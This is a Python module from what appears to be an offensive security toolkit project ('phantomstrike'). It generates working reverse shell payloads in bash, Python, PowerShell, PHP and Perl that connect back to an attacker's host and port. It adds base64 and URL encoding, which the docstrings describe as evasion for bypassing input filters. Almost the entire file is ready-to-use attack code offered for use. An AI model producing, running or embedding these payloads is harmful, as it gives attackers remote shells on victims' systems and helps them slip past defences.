"""
payload/payload_gen.py — PHASE 4 (Weeks 19-21)

Shorter, more contained phase. Generates ready-to-use reverse shell
payloads in multiple languages based on attacker IP/port, plus basic
encoding for evasion.

Build order:
  1. generate_reverse_shell() — string templates for 5 languages
  2. encode_base64()          — for payloads that need to bypass
                                  simple input filters
  3. url_encode()             — for payloads delivered via URL parameters
"""

import base64
import urllib.parse
from phantomstrike.utils import logger


class PayloadGenerator:
    def __init__(self, lhost: str, lport: int):
        self.lhost = lhost
        self.lport = lport

    def generate_reverse_shell(self, language: str) -> str:
        """
        Builds a reverse shell one-liner/script for the given language
        with self.lhost / self.lport substituted in.
        """
        templates = {
            "bash": f"bash -i >& /dev/tcp/{self.lhost}/{self.lport} 0>&1",
            "python": (
                f"import socket,subprocess,os;"
                f"s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);"
                f"s.connect(('{self.lhost}',{self.lport}));"
                f"os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);"
                f"subprocess.call(['/bin/sh','-i'])"
            ),
            "powershell": (
                f"$client = New-Object System.Net.Sockets.TCPClient('{self.lhost}',{self.lport});"
                f"$stream = $client.GetStream();"
                f"[byte[]]$bytes = 0..65535|%{{0}};"
                f"while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){{"
                f"$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);"
                f"$sendback = (iex $data 2>&1 | Out-String );"
                f"$sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';"
                f"$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);"
                f"$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()}};"
                f"$client.Close()"
            ),
            "php": (
                f"<?php $sock=fsockopen('{self.lhost}',{self.lport});"
                f"$proc=proc_open('/bin/sh -i',array(0=>$sock,1=>$sock,2=>$sock),$pipes);?>"
            ),
            "perl": (
                f"use Socket;"
                f"$i='{self.lhost}';$p={self.lport};"
                f"socket(S,PF_INET,SOCK_STREAM,getprotobyname('tcp'));"
                f"if(connect(S,sockaddr_in($p,inet_aton($i)))){{"
                f"open(STDIN,'>&S');open(STDOUT,'>&S');open(STDERR,'>&S');"
                f"exec('/bin/sh -i');}};"
            ),
        }

        if language not in templates:
            raise ValueError(f"Unsupported language: {language}")

        return templates[language]

    def encode_base64(self, payload: str, language: str = None) -> str:
        """
        Base64-encode a payload string.

        Language-aware because PowerShell's -EncodedCommand flag does
        NOT expect plain UTF-8-then-base64 like every other context
        here. PowerShell's internal string type is UTF-16LE (a .NET-ism
        -- .NET strings are natively UTF-16), so -EncodedCommand decodes
        the base64 back into UTF-16LE and interprets it as such. Feed it
        UTF-8-encoded bytes instead and every other byte gets misread as
        part of a 2-byte character -- the command silently garbles.

        Every other language (bash/python/php/perl) just gets pasted or
        piped as a normal string, so plain UTF-8 is correct for those --
        only powershell needs the UTF-16LE detour.
        """
        if language == "powershell":
            encoded_bytes = base64.b64encode(payload.encode("utf-16-le"))
        else:
            encoded_bytes = base64.b64encode(payload.encode("utf-8"))
        return encoded_bytes.decode("utf-8")

    def url_encode(self, payload: str) -> str:
        """
        Also given — straightforward use of urllib.parse.quote().
        Useful when delivering payloads as part of a URL/query string,
        e.g. for XSS payloads from your vuln detector module.
        """
        return urllib.parse.quote(payload)

    def generate(self, language: str, encode: str = None) -> str:
        """
        Main entry point: generates the raw payload, then optionally
        encodes it. Called from main.py.
        """
        payload = self.generate_reverse_shell(language)

        if encode == "base64":
            payload = self.encode_base64(payload, language)
        elif encode == "url":
            payload = self.url_encode(payload)

        return payload
